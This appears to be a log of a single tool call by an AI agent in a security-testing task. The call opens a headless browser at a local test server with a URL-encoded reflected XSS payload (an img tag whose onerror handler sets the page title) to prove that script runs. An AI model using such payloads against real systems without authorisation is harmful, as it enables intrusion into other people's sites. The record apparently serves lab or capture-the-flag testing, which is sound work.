# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, if title changes to XSS it proves reflected img onerror executes JS in browser","directly_call_identifier":"xss_proof_via_url_title_change","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser","timeout":10,"url":"http://127.0.0.1:32851/page?name=%3Cimg%20src%3Dx%20onerror%3Ddocument.title%3D%27XSS%27%3E"}}
```

